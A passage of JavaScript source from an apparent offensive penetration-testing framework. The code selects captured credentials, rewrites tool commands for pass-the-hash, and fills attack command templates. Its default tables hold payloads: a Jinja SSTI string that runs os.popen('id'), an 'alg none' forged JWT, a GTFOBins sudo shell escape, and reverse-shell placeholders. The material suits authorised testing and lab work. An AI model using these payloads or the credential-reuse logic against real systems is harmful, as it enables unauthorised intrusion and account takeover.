        if (sf.state === 'supported' && /^(?:foothold\.windows|winrm\.authenticated|access\.shell|access\.desktop)$/.test(sf.kind)) swOwned[su] = 1;
        else if ((sf.state === 'refuted' && sf.kind === 'credential.validation') || (sf.state === 'supported' && /^blocker\.(?:logon_failure|account_disabled|account_locked|password_expired)$/.test(sf.kind))) swRej[su] = 1;
        else if (sf.state === 'supported' && /^(?:credential\.validated|(?:smb|winrm|rdp|ssh|ldap|mssql)\.authenticated)$/.test(sf.kind)) swPos[su] = 1;
      });
      var swCand = null;
      for (var swi = swRaw.length - 1; swi >= 0; swi--) {
        var swf = swRaw[swi];
        if (!swf || (swf.state && swf.state !== 'supported') || !swf.value) continue;
        if (swScope && swf.scope && swf.scope.indexOf('host:') === 0 && swf.scope !== 'host:target' && swf.scope !== swScope) continue;
        if (!/^credential\.(?:available|plaintext|password|validated)$/.test(swf.kind)) continue;
        var swv = swf.value;
        var swPw = String(swv.password || swv.secret || '').trim();
        var swU = String(swv.user || swv.username || '').replace(/^.*[\\/]/, '').split('@')[0].trim();
        var swULow = swU.toLowerCase();
        if (!swU || !swPw || swOwned[swULow] || swULow === 'keepass_master' || /\$$/.test(swU)) continue;
        if (swv.vaultUnlockOnly || swv.secret_purpose === 'vault_unlock' || swv.kind === 'keepass_master' || swv.method === 'keepass' || swv.hash_type === 'archive') continue;
        if (swv.speculativeCrossDomainReuse || swv.unvalidatedOnTarget) continue;
        if (swRej[swULow] && !swPos[swULow]) continue;
        var isSwWebDb = !!(swv.hash_type === 'md5' || /^(?:hashcat_md5|john_md5)$/i.test(String(swv.method || '')) || /^(?:sqlite|web_db|database)$/i.test(String(swv.via || swv.source || '')));
        if (isSwWebDb && !swPos[swULow]) continue;
        swCand = { user: swU, password: swPw, domain: swv.domain || '' };
        break;
      }
      if (swCand) {
        ctx.user = swCand.user;
        ctx.username = swCand.user;
        ctx.password = swCand.password;
        if (swCand.domain && !ctx.domain) ctx.domain = swCand.domain;
      }
    }
    if (tgt && !isExplicitAnon && !(opts && opts.action && opts.action.id === 'validate-credential') && ctx.user && facts && typeof facts.values === 'function') {
      var actUserBare = String(ctx.user || '').toLowerCase().replace(/^.*[\\/]/, '').split('@')[0];
      var hostScopeStr = 'host:' + tgt;
      var rawAllForNt = (resolved && Array.isArray(resolved.allScopedFacts))
        ? resolved.allScopedFacts
        : ((facts && Array.isArray(facts.facts)) ? facts.facts : []);
      var provenNtOnTgt = '', hasWinrmOrAdminNt = false, hasPlainAuthOnTgt = false, pwRejectedOnTgt = false;
      var curPwFp = (ctx.password && OBOL.facts && OBOL.facts.fingerprint) ? OBOL.facts.fingerprint('pw:' + String(ctx.password)) : '';
      for (var nti = 0; nti < rawAllForNt.length; nti++) {
        var ntf = rawAllForNt[nti];
        if (!ntf || !ntf.value) continue;
        if (ntf.scope !== hostScopeStr) continue;
        var ntv = ntf.value || {};
        var ntu = String(ntv.user || ntv.username || ntv.principal || ntv.identity || '').toLowerCase().replace(/^.*[\\/]/, '').split('@')[0];
        if (!ntu || ntu !== actUserBare) continue;
        if (ntf.state === 'supported' && /^(?:winrm|smb|rdp|wmi|mssql)\.authenticated$|^credential\.validated$|^access\.admin$/.test(ntf.kind || '')) {
          var isNtAuthVal = !!(ntv.auth_method === 'ntlm_hash' || ntv.method === 'pth' || (ntv.nthash && !ntv.password));
          if (isNtAuthVal && (ntv.nthash || ntv.hash)) {
            if (!provenNtOnTgt) provenNtOnTgt = String(ntv.nthash || ntv.hash).toLowerCase();
            if (ntf.kind === 'winrm.authenticated' || ntf.kind === 'access.admin' || ntv.admin === true) hasWinrmOrAdminNt = true;
          } else if (ctx.password && (ntv.password === ctx.password || (curPwFp && ntv.secretFingerprint === curPwFp) || (!ntv.nthash && ntv.auth_method !== 'ntlm_hash' && ntv.method !== 'pth' && !ntv.secretFingerprint))) {
            hasPlainAuthOnTgt = true;
          }
        } else if ((ntf.state === 'refuted' && ntf.kind === 'credential.validation') || (ntf.state === 'supported' && ntf.kind === 'blocker.logon_failure')) {
          if (ctx.password) {
            var rejMatchPw = !ntv.secretFingerprint || (curPwFp && ntv.secretFingerprint === curPwFp) || (ntv.password && String(ntv.password) === String(ctx.password));
            if (rejMatchPw) pwRejectedOnTgt = true;
          }
        }
      }
      var effNtForCurPw = (ctx.password && OBOL.facts && OBOL.facts.effectiveNtHash) ? OBOL.facts.effectiveNtHash({ password: ctx.password }) : '';
      if (provenNtOnTgt && !hasPlainAuthOnTgt && (!ctx.password || pwRejectedOnTgt || (hasWinrmOrAdminNt && effNtForCurPw !== provenNtOnTgt))) {
        ctx.nthash = provenNtOnTgt;
        ctx.password = '';
        ctx._preferNtHash = true;
      }
    }
    return ctx;
  }

  function quoteStateAt(str, idx, shell) {
    var q = '';
    for (var i = 0; i < idx; i++) {
      var ch = str.charAt(i);
      if ((shell === 'powershell' && ch === '`' && q !== "'") || (shell === 'bash' && ch === '\\' && q !== "'")) { i++; continue; }
      if (shell === 'powershell' && q === "'" && ch === "'" && str.charAt(i + 1) === "'") { i++; continue; }
      if (!q && (ch === '"' || (shell !== 'cmd' && ch === "'"))) q = ch;
      else if (q === ch) q = '';
    }
    return q;
  }

  function inferShell(run) {
    if (/^\s*(?:powershell(?:\.exe)?\b|pwsh(?:\.exe)?\b|\$[A-Za-z_][A-Za-z0-9_]*\s*=|\$env:|\[[A-Za-z0-9_.]+\]::|(?:Get|Set|Add|Remove|New|Invoke|Import|Export|Copy|Move|Rename|Start|Stop|Restart|Enable|Disable|Select|Where|ForEach|Test|Out|Format|Write|ConvertTo|ConvertFrom|Resolve|Split|Join|Measure|Sort|Compare|Wait|Expand|Compress|Unblock|Clear|Update|Register|Unregister|Show|Read|Send)-[A-Za-z]|IEX\b)/i.test(run)) return 'powershell';
    if (/^\s*(?:download|upload)\s+["']?\{\{(?:kdbx_file|dump_file)\}\}/i.test(run)) return 'powershell';
    if (/^\s*(?:cmd\s+\/c\b|schtasks\b|reg\s+(?:query|add|save)|icacls\b|net\s+(?:user|localgroup|share|use)|type\s+|(?:hostname|whoami|ipconfig)\b[^\r\n]*&\s*(?:hostname|ipconfig|type)\b|(?:\.\\)?(?:Rubeus|SharpHound|Whisker|KrbRelayUp|Certify|SharpGPOAbuse|SharpSCCM|SharpWSUS|certutil|mimikatz|procdump|GodPotato|PrintSpoofer|JuicyPotato(?:NG)?|SweetPotato|SigmaPotato|accesschk(?:64)?|winPEAS\w*)\.exe\b)/i.test(run)) return 'cmd';
    if (/^\s*(?:hostname|whoami|ipconfig)\b[^\r\n]*;\s*(?:hostname|ipconfig|type|Get-|Copy-|Move-|Set-)/i.test(run)) return 'powershell';
    return 'bash';
  }

  function renderValue(value, key, shell, quote, opts) {
    var s = String(value);
    if (EXPRESSION_TOKENS[key] || (opts.expressionTokens && opts.expressionTokens.indexOf(key) >= 0)) return s;
    if (key === 'target' && !quote && /^[0-9a-zA-Z.:_/-]+(?:\s+[0-9a-zA-Z.:_/-]+)+$/.test(s)) return s;
    if (shell === 'powershell') {
      if (quote === "'") return s.replace(/'/g, "''");
      if (quote === '"') return s.replace(/`/g, '``').replace(/(["$])/g, '`$1');
      return /^[A-Za-z0-9_@%+=:,.\\\/-]+$/.test(s) ? s : "'" + s.replace(/'/g, "''") + "'";
    }
    if (shell === 'cmd') {
      // CMD expands %variables% and delayed !variables! even inside quotes. Refuse
      // unrepresentable literals rather than handing the operator an altered argument.
      if (/["%\r\n\x00]|![^!\r\n]+!/.test(s)) {
        if (opts.errors) opts.errors.push('Cannot safely render ' + key + ' for CMD. Use PowerShell or Bash.');
        return '{{' + key + '}}';
      }
      if (quote === '"') return s;
      return /^[A-Za-z0-9_@+=:,.\\\/-]+$/.test(s) ? s : '"' + s + '"';
    }
    if (quote === "'") return s.replace(/'/g, "'\\''");
    if (quote === '"') return s.replace(/(["\\$`])/g, '\\$1');
    if (PATH_TOKENS.test(key) && /^~\//.test(s)) {
      return /^[A-Za-z0-9_@%+=:,.\/-]+$/.test(s.slice(1)) ? s : '"$HOME"' + shellQuote(s.slice(1));
    }
    return shellQuote(s);
  }

  // Live engagement defaults: ONLY genuine protocol constants, attacker-controlled staging/listener
  // parameters, and safe local tool syntax parameters. Target-specific identities, paths, services,
  // ports, and loot artifacts live in EARNED_TOKENS (with PREVIEW_EXAMPLES for unbound reference views).
  var TOKEN_DEFAULTS = {
    app_path: 'app',
    arsenal_www: '/home/kali/.obol/arsenal/www',
    attacker_computer: 'evilpc',
    attacker_port: '8000',
    branch: 'main',
    chisel_port: '8080',
    ciphertext: '0822455D0A16',
    cmd: 'id',
    command: 'whoami',
    community: 'public',
    cookie: 'session',
    cookie_payload: 'eyJ1c2VyIjoiYWRtaW4ifQ==',
    database: 'mysql',
    default_size: '0',
    endpoint: 'api/v1',
    exploit_binary: '.\\exploit.exe',
    exploit_src: 'exploit.c',
    fail_string: 'Invalid',
    file: 'request.txt',
    filename: 'proof.txt',
    fmt: 'raw-md5',
    forged_jwt: 'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJyb2xlIjoiYWRtaW4ifQ.',
    form_body: 'username=^USER^&password=^PASS^',
    form_path: '/login',
    http_port: '8000',
    image: 'alpine',
    index: '_all',
    kb_or_cve: 'CVE-2024-0000',
    kerberos_command: 'impacket-getTGT',
    kernel: '5.4.0',
    lhttp_port: '8000',
    ligolo_port: '11601',
    local_path: 'loot.txt',
    lport: '443',
    mode: '0',
    module: 'files',
    new_password: 'Passw0rd123!',
    newpass: 'Passw0rd123!',
    nmap_nse_scripts: 'default,safe',
    nsclient_password: 'password',
    oracle_sid: 'XE',
    passphrase: 'password',
    payload: 'whoami',
    payload_path: 'C:\\Windows\\Temp\\shell.exe',
    phpsessid: 'sessionid',
    preview_endpoint: 'preview',
    record_name: 'obolrecord',
    remote_path: 'loot.txt',
    request_id: '1',
    rid: '500',
    script: 'query.sql',
    session: 'session=placeholder',
    sid: 'XE',
    socks_port: '1080',
    spoofed_name: 'evilpc',
    srvport: '8080',
    ssti_rce_payload: '{{7*7}}',
    ssti_shell_payload: '{{self.__init__.__globals__.__builtins__.__import__("os").popen("id").read()}}',
    stage_port: '8000',
    stream_id: '1',
    stream_name: 'stream',
    table: 'users',
    target_doc_path: 'C:\\Users\\Public',
    target_file: '/etc/passwd',
    type: 'md5',
    upload_path: 'uploads',
    url_param: 'url',
    wildcard_size: '0',
    wordlist_or_pass: '/usr/share/wordlists/rockyou.txt'
  };

  // Illustrative placeholders strictly for non-engagement reference previews (opts.previewMode === true).
  // Never consulted during live Cockpit, coach ranking, or greedy replay command filling.
  var PREVIEW_EXAMPLES = {
    access_key: '<aws-access-key>',
    app_base_path: '/var/www/html',
    archive: 'backup.zip',
    archive_dir: '/var/backups',
    artifact_file: 'service-helper.exe',
    artifact_url: 'ftp://192.0.2.10/service-helper.exe',
    backup_archive: '/var/backups/backup.tgz',
    basedn: 'DC=example,DC=internal',
    bearer: '<bearer-jwt>',
    binary: '/usr/bin/env',
    blob: 'A1B2C3D4E5F60718293A4B5C6D7E8F90',
    ca_name: 'CORP-CA',
    cert_file: 'user.pfx',
    clsid: '{00000000-0000-0000-0000-000000000001}',
    core: 'core0',
    cpassword: '<gpp-cpassword>',
    credential_blob: 'A1B2C3D4E5F60718293A4B5C6D7E8F90',
    custom_bin: '/usr/local/bin/custom-helper',
    custom_bin_dir: '/usr/local/bin',
    custom_bin_name: 'custom-helper',
    dahash: '<da-nt-hash>',
    dauser: 'Administrator',
    db_file: 'app.sqlite3',
    sqlite_table: 'users',
    dc: 'dc.example.internal',
    dc_account: 'DC$',
    dc_fqdn: 'dc.example.internal',
    dc_netbios: 'DC',
    dll_name: 'customlib',
    dll_path: 'C:\\App\\bin',
    doas_user: 'root',
    doas_cmd: '/bin/sh',
    domain: 'example.internal',
    domain_sid: 'S-1-5-21-1000000000-1000000000-1000000000',
    dump_file: 'keepass.dmp',
    edb_file: 'exploit.py',
    edb_id: '50000',
    edb_path: 'exploit/exploit.py',
    encrypted_file: 'secret.gpg',
    endpoint_method: 'POST',
    endpoint_param: 'username',
    endpoint_path: '/api/check',
    export: '/srv/nfs',
    extra_sid: 'S-1-5-21-2000000000-2000000000-2000000000-519',
    file_path: 'document.docm',
    flag_path_local: '/home/user/local.txt',
    flag_path_root: '/root/proof.txt',
    flag_smb_path_local: 'Users\\user\\Desktop\\local.txt',
    forest_root_sid: 'S-1-5-21-2000000000-2000000000-2000000000',
    gmsa_account: 'svc_app',
    gpo_id: '{31B2F340-016D-11D2-945F-00C04FB984F9}',
    group: 'Domain Admins',
    abuse_groups_quoted: "'Domain Admins'",
    hash: '<captured-hash>',
    hashfile: 'loot/hashes.txt',
    hijack_name: 'helper',
    hostname: 'app.example.internal',
    installer_url: 'http://192.0.2.10/install/index.php',
    instance: 'i-0123456789abcdef0',
    internal_host: '10.10.20.10',
    jdwp_port: '8000',
    kdbx_file: 'Database.kdbx',
    kdbx_file_base: 'Database.kdbx',
    key_file: 'id_rsa',
    keyfile: 'id_rsa',
    krbtgt_aes256: '<krbtgt-aes256-key>',
    krbtgt_hash: '<krbtgt-nt-hash>',
    listener_port: '8080',
    local_port: '18080',
    lsass_pid: '<lsass-pid>',
    masterkey_file: '11111111-2222-3333-4444-555555555555',
    masterkey_hex: '<dpapi-masterkey-hex>',
    neighbor_hosts: '10.10.20.0/24',
    nmap_ports: '22,80,445',
    nthash: '<nt-hash>',
    ntlm_hashes_space: '8846f7eaee8fb117ad06bdd830b7586c',
    password: '<password>',
    path: 'database.mdb',
    pfx: 'cert.pfx',
    pipe_name: 'custom_pipe',
    pivot_subnet: '10.10.20.0/24',
    port: '8080',
    project: 'target-project',
    ref_file: '/etc/custom/app.conf',
    ref_file_dir: '/etc/custom',
    relay_target: '10.10.20.15',
    resource_group: 'rg-app',
    reuse_secret: '<password>',
    reuse_user: '<username>',
    root_device: '/dev/sda1',
    root_script: '/usr/local/bin/cleanup.sh',
    root_script_dir: '/usr/local/bin',
    script_dir: '/usr/local/lib',
    script_path: '/usr/local/lib/job.py',
    script_name: 'job.py',
    registry_key: 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\VulnService',
    sudo_third_party_path: '/usr/bin/ansible-playbook',
    sudo_third_party_bin: 'ansible-playbook',
    secret: '<app-secret>',
    secret_key: '<aws-secret-key>',
    service: 'VulnService',
    service_binary: 'C:\\App\\service.exe',
    perm_mode: 'binary_write',
    unquoted_binary: 'C:\\Program Files\\Sub.exe',
    service_port: '8080',
    share: 'Shares',
    socket_path: '/run/screen/S-root/1234.pts',
    source_path: '/app/main.py',
    spn_host: 'srv.example.internal',
    ssh_key_path: 'id_rsa',
    ssh_pubkey: 'ssh-ed25519 AAAA_KALI_ED25519_PUBKEY kali@obol',
    ssh_user: '<username>',
    all_web_origins: 'http://127.0.0.1',
    staged_b64: '<base64-payload>',
    ps_revshell_b64: '<base64-revshell>',
    sudo_auth_b64: '<sudo-auth-b64>',
    sudo_command: '/usr/bin/python3',
    gtfobins_sudo: 'sudo find . -exec /bin/sh \\; -quit',
    gtfobins_suid: '/usr/local/bin/suid-helper -p',
    sudo_password: '<password>',
    sudo_user: '<user>',
    suid_bin: '/usr/local/bin/suid-helper',
    suid_binary: '/usr/local/bin/suid-helper',
    hijack_cmd: 'helper',
    relative_cmd: 'helper',
    switch_candidates_b64: '<switch-candidates-b64>',
    switch_password: '<password>',
    switch_user: '<local-user>',
    switch_users: '<local-user>',
    target_computer: 'SRV01',
    target_sam: 'target_user',
    task_name: '\\CustomTask',
    task_target: 'C:\\App\\job.bat',
    template: 'VulnTemplate',
    token: '<jwt-or-api-token>',
    unit: 'custom.service',
    unit_path: '/etc/systemd/system/custom.service',
    user: '<username>',
    user_sid: 'S-1-5-21-1000000000-1000000000-1000000000-1101',
    userlist: 'loot/users.txt',
    vhd_path: 'backup.vhdx',
    victim_fqdn: 'srv.example.internal',
    viewstate: '<viewstate-b64>',
    vm_name: 'app-vm',
    vnc_hex: '<vnc-hex>',
    vnc_hex_or_file: '<vnc-hex>',
    vnc_hex_pass: '<vnc-hex>',
    writable_dir: '/var/backups/jobs'
  };

  function isWinrmSslOnlyForCmd(facts) {
    if (root.OBOL && root.OBOL.pack && typeof root.OBOL.pack.isWinrmSslOnly === 'function') {
      return root.OBOL.pack.isWinrmSslOnly(facts);
    }
    if (!facts || typeof facts.has !== 'function') return false;
    var winrmVals = typeof facts.values === 'function' ? (facts.values('winrm.reachable') || []) : [];
    var has5985 = facts.has('port:5985') || facts.has('host.winrm_enabled')
      || winrmVals.some(function (v) { return Number(v && v.port) === 5985; })
      || openPorts(facts).indexOf(5985) >= 0;
    if (has5985) return false;
    return facts.has('port:5986')
      || openPorts(facts).indexOf(5986) >= 0
      || winrmVals.some(function (v) { return Number(v && v.port) === 5986 || /ssl|wsmans/i.test(String((v && v.service) || '')); });
  }

  // Explicit allowlist for genuine protocol-null / local-token defaults on EARNED_TOKENS.
  function isProtocolNullAllowed(key, defVal, opts, facts) {
    var actId = (opts && opts.action && opts.action.id) ? String(opts.action.id) : '';
    var fObj = (facts && typeof facts.has === 'function') ? facts : (opts && opts.facts && typeof opts.facts.has === 'function' ? opts.facts : null);
    if ((key === 'user' || key === 'username' || key === 'password') && defVal === '' && (actId === 'rpc-endpoint-abuse' || !actId)) {
      return true;
    }
    if ((key === 'user' || key === 'username' || key === 'password') && defVal === 'anonymous'
        && actId === 'ftp-webroot-upload-webshell'
        && fObj && (fObj.has('ftp.anon_write') || fObj.has('ftp.anonymous_login'))) {
      return true;
    }
    if (key === 'domain' && defVal === '.' && fObj && (fObj.has('foothold.windows') || fObj.has('os.windows') || fObj.has('smb.authenticated') || fObj.has('winrm.authenticated') || fObj.has('rdp.authenticated') || fObj.has('rdp.reachable') || fObj.has('port:3389'))) {
      return true;
    }
    if (key === 'user' && defVal === 'Administrator'
        && actId === 'seimpersonate'
        && fObj && fObj.has('foothold.windows')) {
      return true;
    }
    return false;
  }

  // A single pass ensures discovered values cannot introduce new template tokens.
  function fillTemplate(text, facts, opts) {
    if (!text) return '';
    opts = opts || {};
    var cmd = String(text).split('\\{\\{').join(LIT_OPEN).split('\\}\\}').join(LIT_CLOSE);
    var ctx = opts._prebuiltCtx || buildContext(facts, opts), shell = opts.shell || inferShell(cmd);
    // When an NT-hash-only credential is active (no cleartext password, nthash present),
    // automatically adapt AD tool templates from -p '{{password}}' / domain/user:{{password}} to Pass-the-Hash.
    if (!ctx.password && ctx.nthash && cmd.indexOf('{{password}}') >= 0) {
      if (/\b(?:nxc|netexec|crackmapexec|cme|smbmap|evil-winrm|pywhisker(?:\.py)?|targetedKerberoast(?:\.py)?)\b/i.test(cmd)) {
        cmd = cmd.replace(/(\s)-p\s+(?:'\{\{password\}\}'|"\{\{password\}\}"|\{\{password\}\})/g, "$1-H '{{nthash}}'");
      } else if (/\b(?:bloodyAD|dnstool(?:\.py)?|sccmhunter(?:\.py)?)\b/i.test(cmd)) {
        cmd = cmd.replace(/(\s)-p\s+(?:'\{\{password\}\}'|"\{\{password\}\}"|\{\{password\}\})/g, "$1-p ':{{nthash}}'");
      } else if (/\bcertipy(?:-ad)?\b/i.test(cmd)) {
        cmd = cmd.replace(/(\s)-p\s+(?:'\{\{password\}\}'|"\{\{password\}\}"|\{\{password\}\})/g, "$1-hashes ':{{nthash}}'");
      } else if (/\bbloodhound-python\b/i.test(cmd)) {
        cmd = cmd.replace(/(\s)-p\s+(?:'\{\{password\}\}'|"\{\{password\}\}"|\{\{password\}\})/g, "$1--hashes 'aad3b435b51404eeaad3b435b51404ee:{{nthash}}'");
      } else if (/\bxfreerdp3?\b/i.test(cmd)) {
        cmd = cmd.replace(/\/p:(?:'\{\{password\}\}'|"\{\{password\}\}"|\{\{password\}\})/g, "/pth:{{nthash}}");
      } else if (/\b(?:smbclient|rpcclient|net\s+rpc)\b/i.test(cmd)) {
        cmd = cmd.replace(/(-U\s+)(['"])([^'"]*?)%\{\{password\}\}\2/g, "$1$2$3%{{nthash}}$2 --pw-nt-hash");
        cmd = cmd.replace(/(-U\s+\S+?)%(?:'\{\{password\}\}'|"\{\{password\}\}"|\{\{password\}\})/g, "$1%{{nthash}} --pw-nt-hash");
      } else if (/\b(?:impacket-[\w-]+|(?:GetUserSPNs|GetNPUsers|Get-GPPPassword|raiseChild|secretsdump|ticketer|findDelegation|addcomputer|rbcd|dacledit|owneredit|getST|getTGT|psexec|wmiexec|smbexec|atexec|dcomexec|mssqlclient|noPac|goldenPac|lookupsid|rpcdump|samrdump|services|reg)(?:\.py)?)\b/i.test(cmd)) {
        cmd = cmd.replace(/(['"])(\{\{domain\}\}\/\{\{(?:user|username)\}\}):\{\{password\}\}(@[^'"]+)?\1(@\S+)?/g, function (_, q, ident, inAt, outAt) {
          return q + ident + (inAt || '') + q + (outAt || '') + " -hashes ':{{nthash}}'";
        });
        cmd = cmd.replace(/(['"]?\{\{domain\}\}['"]?\/['"]?\{\{(?:user|username)\}\}['"]?):(?:'\{\{password\}\}'|"\{\{password\}\}"|\{\{password\}\})(@\S+)?/g, function (_, ident, outAt) {
          return ident + (outAt || '') + " -hashes ':{{nthash}}'";
        });
        cmd = cmd.replace(/(\s)-p\s+(?:'\{\{password\}\}'|"\{\{password\}\}"|\{\{password\}\})/g, "$1-hashes ':{{nthash}}'");
      }
    }
    if (ctx._reuseSecretIsNtHash && cmd.indexOf('{{reuse_secret}}') >= 0) {
      if (/\b(?:nxc|netexec|crackmapexec|cme|smbmap|evil-winrm|pywhisker(?:\.py)?|targetedKerberoast(?:\.py)?)\b/i.test(cmd)) {
        cmd = cmd.replace(/(\s)-p\s+(?:'\{\{reuse_secret\}\}'|"\{\{reuse_secret\}\}"|\{\{reuse_secret\}\})/g, "$1-H '{{reuse_secret}}'");
      }
    }
    cmd = cmd.replace(/\{\{([a-zA-Z0-9_]+)(?:\|((?:\{\{[a-zA-Z0-9_]+\}\}|[^{}])*))?\}\}/g, function (placeholder, key, defVal, offset) {
      var value = ctx[key];
      if (key === 'http_port' || key === 'attacker_port' || key === 'stage_port' || key === 'lhttp_port') {
        var beforeSt = cmd.slice(0, offset);
        var isStagingNote = Boolean(opts && ((opts.extra && opts.extra._stagingHttpPort) || (opts.params && opts.params._stagingHttpPort)));
        if (key !== 'http_port'
          || /(?:\{\{(?:lhost|attacker_ip)\}\}|\$LHOST|\$\{LHOST\}):$/.test(beforeSt)
          || /\b(?:http\.server|SimpleHTTPServer|updog\s+(?:-p|--port)|php\s+-S\s+[^:\s]*:|--webport)\s*['"]?$/.test(beforeSt)
          || (isStagingNote && !/\{\{(?:target|rhost|hostname|vhost)\}\}:$/.test(beforeSt))) {
          value = ctx.lhttp_port || ctx.stage_port || '80';
        }
      }
      if (key === 'target' && value && /\brustscan\b/i.test(cmd) && /\s/.test(String(value))) {
        value = String(value).trim().replace(/\s+/g, ',');
      }
      if ((key === 'target_sam' || key === 'victim') && value && /\b(?:setuserinfo2|net\s+rpc\s+password|Set-ADAccountPassword|bloodyAD\b[^\r\n]*\bset\s+password)\b/i.test(cmd)) {
        var vl = String(value).trim().toLowerCase();
        var isGrp = vl.indexOf(' ') >= 0 || /^(?:domain admins|enterprise admins|administrators|exchange windows permissions|account operators|organization management|backup operators|server operators|dnsadmins|print operators|group policy creator owners|key admins|enterprise key admins)$/.test(vl);
        if (isGrp) value = ctx.target_user || 'Administrator';
      }
      if (key === 'domain' && ctx.user) {
        var before = cmd.slice(0, offset), after = cmd.slice(offset + placeholder.length);
        var principalRealm = /\{\{(?:user|username)\}\}@['"]?$/.test(before) || /^(?:\/|\\+)\{\{(?:user|username)\}\}/.test(after);
        var authFlag = (/(?:^|\s)(?:-d|--domain|-domain)\s+['"]?$/.test(before)
          && /\b(?:nxc|netexec|crackmapexec|smbmap|smbclient|rpcclient)\b/.test(cmd))
          || (/\/d:['"]?$/.test(before) && /\bxfreerdp3?\b/i.test(cmd));
        if (ctx.auth_realm && (principalRealm || authFlag)) {
          var realmStr = String(ctx.auth_realm || '').trim();
          var isAdHostForRealm = !!(facts && typeof facts.has === 'function' && (
            facts.has('ad.domain_known') || facts.has('ad.domain_controller') || facts.has('kerberos.reachable') || facts.has('port:88')
            || (ctx.domain && String(ctx.domain).indexOf('.') > 0 && String(ctx.domain).toLowerCase() !== 'workgroup')
          ));
          var isLocalCredForRealm = !!ctx._isLocalAccountType;
          var isWorkgroupOrIpRealm = /^\d{1,3}(?:\.\d{1,3}){3}$/.test(realmStr)
            || /^workgroup$/i.test(realmStr)
            || (isLocalCredForRealm && !isAdHostForRealm)
            || (!isAdHostForRealm && (
              (facts && typeof facts.has === 'function' && facts.has('host.workgroup'))
              || (ctx.hostname && realmStr.toLowerCase() === String(ctx.hostname).split('.')[0].toLowerCase())
              || realmStr.indexOf('.') < 0
            ));
          value = isWorkgroupOrIpRealm ? '.' : realmStr;
        } else if ((value === undefined || value === null || value === '')
          && (principalRealm || authFlag)
          && !opts._keepDefaultedAsToken
          && (ctx.password || ctx.nthash)
          && facts && typeof facts.has === 'function'
          && !facts.has('ad.domain_known')
          && !facts.has('ad.domain_controller')
          && !facts.has('kerberos.reachable')
          && !facts.has('port:88')
          && (facts.has('foothold.windows') || facts.has('os.windows') || facts.has('rdp.reachable') || facts.has('smb.reachable') || facts.has('port:3389') || facts.has('port:445'))) {
          value = '.';
        }
      }
      if (value === undefined || value === null || value === '') {
        var fallback;
        if (opts && opts.previewMode === true) {
          fallback = defVal !== undefined ? defVal : (Object.prototype.hasOwnProperty.call(PREVIEW_EXAMPLES, key) ? PREVIEW_EXAMPLES[key] : (Object.prototype.hasOwnProperty.call(TOKEN_DEFAULTS, key) ? TOKEN_DEFAULTS[key] : undefined));
        } else if (EARNED_TOKENS[key]) {
          fallback = (defVal !== undefined && isProtocolNullAllowed(key, defVal, opts, facts)) ? defVal : undefined;
        } else {
          fallback = defVal !== undefined ? defVal : (Object.prototype.hasOwnProperty.call(TOKEN_DEFAULTS, key) ? TOKEN_DEFAULTS[key] : undefined);
        }
        if (fallback === undefined) return placeholder;
        value = String(fallback).replace(/\{\{([a-zA-Z0-9_]+)\}\}/g, function (nested, name) {
          return ctx[name] !== undefined && ctx[name] !== null && ctx[name] !== '' ? String(ctx[name]) : nested;
        });
        if (value === '' || /^\{?\{\{[a-zA-Z0-9_|]+\}\}\}?$/.test(value)) return value;
        if (opts._defaultedTokens && opts._defaultedTokens.indexOf(key) === -1) opts._defaultedTokens.push(key);
        if (opts._defaultValues) opts._defaultValues[key] = value;
        if (opts._keepDefaultedAsToken) return '{{' + key + '}}';
      }
      return renderValue(value, key, shell, quoteStateAt(cmd, offset, shell), opts);
    });
    var outCmd = cmd.split(LIT_OPEN).join('{{').split(LIT_CLOSE).join('}}');
    outCmd = outCmd.replace(/(^|[;&|(]\s*)((?:rlwrap(?:\s+-[A-Za-z]+)*\s+)?(?:python3?|py)\s+(?:-[A-Za-z]+\s+)*-m\s+http\.server\s+(\d{2,5})\b)/g, function (full, sep, rest, pNum) {
      var n = parseInt(pNum, 10);
      if (n > 0 && n < 1024 && !/\bsudo\s*$/.test(sep)) return sep + 'sudo ' + rest;
      return full;
    });
    outCmd = outCmd.replace(/(^|[;&|(]\s*)((?:rlwrap(?:\s+-[A-Za-z]+)*\s+)?(?:nc|ncat)\s+-(?:lvnp|lnvp|nlvp|lp)\s+(\d{2,5})\b)/g, function (full, sep, rest, pNum) {
      var n = parseInt(pNum, 10);
      if (n > 0 && n < 1024 && !/\bsudo\s*$/.test(sep)) return sep + 'sudo ' + rest;
      return full;
    });
    if (ctx._localSamOnDomainHost) {
      outCmd = _injectLocalAuthPerSegment(outCmd);
    }
    if (isWinrmSslOnlyForCmd(facts) && /\bevil-winrm(?:-py)?\b/i.test(outCmd)) {
      outCmd = outCmd.replace(/\b(evil-winrm(?:-py)?)\b([^\r\n;|&]*)/gi, function (full, bin, tail) {
        if (/(?:^|\s)(?:-S|--ssl)(?=\s|$)/.test(tail)) return full;
        return bin + ' -S' + tail;
      });
    }
    if (/\b(?:nxc|netexec|crackmapexec|cme)\s+ssh\b/i.test(outCmd) && !/(?:^|\s)--port\b/i.test(outCmd)) {
      var sshPortsList = openPorts(facts);
      if (sshPortsList.length && sshPortsList.indexOf(22) < 0) {
        var altSshPort = sshPortsList.indexOf(2222) >= 0 ? 2222 : 0;
        if (!altSshPort && facts && Array.isArray(facts.facts)) {
          for (var spi = 0; spi < facts.facts.length; spi++) {
            var spf = facts.facts[spi];
            var spM = (spf && (!spf.state || spf.state === 'supported')) ? /^port:(\d+)$/.exec(spf.kind || '') : null;
            if (!spM) continue;
            var spNum = Number(spM[1]);
            if (spNum !== 22 && spf.value && /^ssh/i.test(String(spf.value.service || ''))) { altSshPort = spNum; break; }
          }
        }
        if (altSshPort) {
          outCmd = outCmd.replace(/(\b(?:nxc|netexec|crackmapexec|cme)\s+ssh\s+\S+)/i, '$1 --port ' + altSshPort);
        }
      }
    }
    if (/^\s*(?:sshpass\s+(?:-p\s*(?:'[^']*'|"[^"]*"|\S+)|-[ef])\s+)?ssh\s+(?!-keygen\b)/i.test(outCmd) && !/\bssh\b[^\r\n;|&]*\s-p\s+\d+/.test(outCmd)) {
      var sshCliPorts = openPorts(facts);
      if (sshCliPorts.length && sshCliPorts.indexOf(22) < 0) {
        var altSshCliPort = sshCliPorts.indexOf(2222) >= 0 ? 2222 : 0;
        if (!altSshCliPort && facts && Array.isArray(facts.facts)) {
          for (var spci = 0; spci < facts.facts.length; spci++) {
            var spcf = facts.facts[spci];
            var spcM = (spcf && (!spcf.state || spcf.state === 'supported')) ? /^port:(\d+)$/.exec(spcf.kind || '') : null;
            if (!spcM) continue;
            var spcNum = Number(spcM[1]);
